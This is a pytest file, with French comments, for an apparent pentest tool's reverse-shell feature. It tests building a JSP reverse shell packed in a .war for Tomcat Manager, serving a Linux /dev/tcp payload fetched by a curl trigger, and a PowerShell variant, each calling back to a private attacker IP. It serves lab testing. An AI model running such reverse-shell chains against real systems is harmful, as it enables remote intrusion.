"""Reverse shell en une commande : payload servi + listener + trigger (point 13 DarkTrust)."""

import socket
import threading
import time

import pytest
from fastapi.testclient import TestClient

from chocoscan import revshells, shells
from chocoscan.server import create_app

TOKEN = "test-token"
H = {"X-Token": TOKEN}


@pytest.fixture
def client():
    with TestClient(create_app(TOKEN)) as c:
        yield c


def _make_ws(client):
    client.post("/api/workspaces", headers=H, json={"name": "box", "target": "10.10.11.5"})


# ── staging (logique pure) ────────────────────────────────────────────────────

def test_build_war_est_un_zip_valide_avec_un_seul_jsp():
    """Le .war du Tomcat Manager (Jerry) : un seul .jsp à la racine, qui relaie bien lhost/lport."""
    import io
    import zipfile
    name, data = revshells.build_war("10.10.14.5", 4444, "p0wned")
    assert name == "p0wned"
    z = zipfile.ZipFile(io.BytesIO(data))
    assert z.namelist() == ["p0wned.jsp"]
    jsp = z.read("p0wned.jsp").decode()
    assert '"10.10.14.5"' in jsp and "port=4444" in jsp
    with pytest.raises(ValueError):
        revshells.build_war("pas-une-ip", 4444)


def test_api_revshell_war_telecharge_le_fichier(client):
    import io
    import zipfile
    r = client.get("/api/revshells/war", headers=H, params={"lhost": "10.10.14.5", "lport": 4444})
    assert r.status_code == 200 and r.headers["content-type"] == "application/java-archive"
    assert 'filename="shell.war"' in r.headers["content-disposition"]
    assert zipfile.ZipFile(io.BytesIO(r.content)).namelist() == ["shell.jsp"]
    r = client.get("/api/revshells/war", headers=H, params={"lhost": "pas-une-ip", "lport": 4444})
    assert r.status_code == 400


def test_staging_linux_sert_un_sh_et_un_trigger_curl():
    plan = revshells.staging("10.10.14.2", 4444, "linux", 8000)
    assert plan["filename"] == "rev.sh"
    assert "/dev/tcp/10.10.14.2/4444" in plan["content"]
    assert plan["url"] == "http://10.10.14.2:8000/rev.sh"
    assert any("curl" in t["cmd"] for t in plan["trigger"])


def test_staging_windows_sert_un_ps1():
    plan = revshells.staging("10.10.14.2", 9001, "windows", 8000)
    assert plan["filename"] == "rev.ps1"
    assert any("powershell" in t["cmd"].lower() for t in plan["trigger"])


def test_staging_refuse_port_http_egal_au_listener():
    with pytest.raises(ValueError):
        revshells.staging("10.10.14.2", 8000, "linux", 8000)
    with pytest.raises(ValueError):
        revshells.staging("pas-une-ip", 4444, "linux", 8000)


# ── endpoint : monte la chaîne ────────────────────────────────────────────────

def _nothing_listens(monkeypatch):
    """Les jobs sont faux : les ports paraissent libres, et le serveur du payload prêt."""
    async def ready(*a, **k):
        return True
    monkeypatch.setattr("chocoscan.shells.port_is_free", lambda *a, **k: True)
    monkeypatch.setattr("chocoscan.shells.wait_listening", ready)


def test_revshell_monte_la_chaine(client, monkeypatch):
    _make_ws(client)
    started = []

    async def fake_start(self, ws, tool, argv, out_base, **kwargs):
        started.append((tool.id, argv))
        from chocoscan.jobs import Job
        job = Job(id=f"{tool.id}-job", workspace=ws.name, tool=tool.id,
                  tool_name=tool.name, argv=argv)
        self.jobs[job.id] = job
        return job
    monkeypatch.setattr("chocoscan.jobs.JobManager.start", fake_start)
    _nothing_listens(monkeypatch)

    r = client.post("/api/workspaces/box/revshell", headers=H,
                    json={"lhost": "10.10.14.2", "lport": 4444, "os": "linux"})
    assert r.status_code == 200
    data = r.json()
    assert data["filename"] == "rev.sh"
    assert data["url"].startswith("http://10.10.14.2:")
    assert any("curl" in t["cmd"] for t in data["trigger"])
    assert data["serve_job"] == "serve-peas-job" and data["listener_job"] == "listener-job"
    assert data["http_port"] != 4444
    assert {tool for tool, _ in started} == {"serve-peas", "listener"}
    from chocoscan.workspace import Workspace
    payload = Workspace("box").dir / "revshell" / "rev.sh"
    assert payload.is_file() and "/dev/tcp/10.10.14.2/4444" in payload.read_text()


def _fake_jobs(monkeypatch, on_start=None):
    started = []

    async def fake_start(self, ws, tool, argv, out_base, **kwargs):
        from chocoscan.jobs import Job
        job = Job(id=f"{tool.id}-{len(started)}", workspace=ws.name, tool=tool.id,
                  tool_name=tool.name, argv=argv)
        self.jobs[job.id] = job
        self._save_meta(ws, job)               # list_jobs part des .job.json
        started.append(job)
        if on_start:
            on_start(job)
        return job
    monkeypatch.setattr("chocoscan.jobs.JobManager.start", fake_start)
    if on_start is None:
        _nothing_listens(monkeypatch)
    return started


def _revshell(client, **body):
    return client.post("/api/workspaces/box/revshell", headers=H,
                       json={"lhost": "10.10.14.2", "lport": 4444, **body})


def test_deuxieme_clic_reutilise_serveur_et_listener_en_attente(client, monkeypatch):
    _make_ws(client)
    started = _fake_jobs(monkeypatch)
    first = _revshell(client).json()
    again = _revshell(client).json()
    assert first["reused"] == [] and again["reused"] == ["serveur", "listener"]
    assert (again["serve_job"], again["listener_job"]) == (first["serve_job"], first["listener_job"])
    assert again["url"] == first["url"] and len(started) == 2


def _free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def test_commande_donnee_quand_le_payload_est_vraiment_servi(client, monkeypatch):
    """Sur une machine chargée, le serveur met un instant à écouter : une commande lancée
    avant ne trouverait personne, et le shell n'arriverait jamais."""
    _make_ws(client)
    stop = threading.Event()

    def serve_late(job):
        def run():
            time.sleep(0.4)
            with socket.create_server(("127.0.0.1", int(job.argv[3]))):
                stop.wait(10)
        if job.tool == "serve-peas":
            threading.Thread(target=run, daemon=True).start()
    _fake_jobs(monkeypatch, serve_late)
    try:
        data = _revshell(client, lport=_free_port()).json()
        socket.create_connection(("127.0.0.1", data["http_port"]), timeout=3).close()
    finally:
        stop.set()
    assert data["serve_job"] and data["notes"] == []


def test_serveur_du_payload_arrete_n_est_pas_annonce(client, monkeypatch):
    _make_ws(client)

    def crash(job):
        if job.tool == "serve-peas":
            job.status = "failed"
    _fake_jobs(monkeypatch, crash)
    before = time.monotonic()
    data = _revshell(client, lport=_free_port()).json()
    assert data["serve_job"] is None and data["listener_job"]
    assert "arrêté" in data["notes"][0]
    assert time.monotonic() - before < 3          # rien à attendre d'un serveur mort


def test_serveur_du_payload_trop_lent_est_signale(client, monkeypatch):
    _make_ws(client)
    _fake_jobs(monkeypatch, lambda job: None)     # lancé, mais n'écoute jamais
    monkeypatch.setattr(shells, "SERVER_WAIT", 0.2)
    data = _revshell(client, lport=_free_port()).json()
    assert data["serve_job"] and "attends" in data["notes"][0]


def test_autre_port_nouveau_listener_et_shell_deja_recu_propose_un_port_libre(client, monkeypatch):
    _make_ws(client)
    started = _fake_jobs(monkeypatch)
    _revshell(client)
    assert _revshell(client, lport=4445).json()["reused"] == ["serveur"]      # autre port
    for job in started:
        job.shell_connected = job.tool == "listener"
    r = _revshell(client)                                                     # 4444 a déjà son shell
    assert r.status_code == 400 and "essaie 4446" in r.json()["detail"]
    assert [j.tool for j in started].count("serve-peas") == 1


def test_os_de_la_session_suit_la_cible(client, monkeypatch):
    _make_ws(client)
    _fake_jobs(monkeypatch)
    data = _revshell(client, os="windows").json()
    sess = client.get("/api/workspaces/box/shells", headers=H).json()["sessions"]
    assert [s["os"] for s in sess if s["id"] == data["listener_job"]] == ["windows"]


def test_port_occupe_refuse_sans_rien_lancer(client, monkeypatch):
    _make_ws(client)
    started = _fake_jobs(monkeypatch)
    monkeypatch.setattr("chocoscan.shells.port_is_free", lambda port, *a: port != 4444)
    r = _revshell(client)
    assert r.status_code == 400 and "4444" in r.json()["detail"]
    assert started == []


def test_payload_linux_sans_retour_chariot(client, monkeypatch):
    _make_ws(client)
    _fake_jobs(monkeypatch)
    _revshell(client)
    from chocoscan.workspace import Workspace
    assert b"\r" not in (Workspace("box").dir / "revshell" / "rev.sh").read_bytes()


def test_revshell_port_invalide_refuse(client, monkeypatch):
    _make_ws(client)
    r = client.post("/api/workspaces/box/revshell", headers=H,
                    json={"lhost": "pas-une-ip", "lport": 4444})
    assert r.status_code == 400


def test_revshell_demande_un_jeton(client):
    _make_ws(client)
    assert client.post("/api/workspaces/box/revshell",
                       json={"lhost": "10.10.14.2", "lport": 4444}).status_code == 401
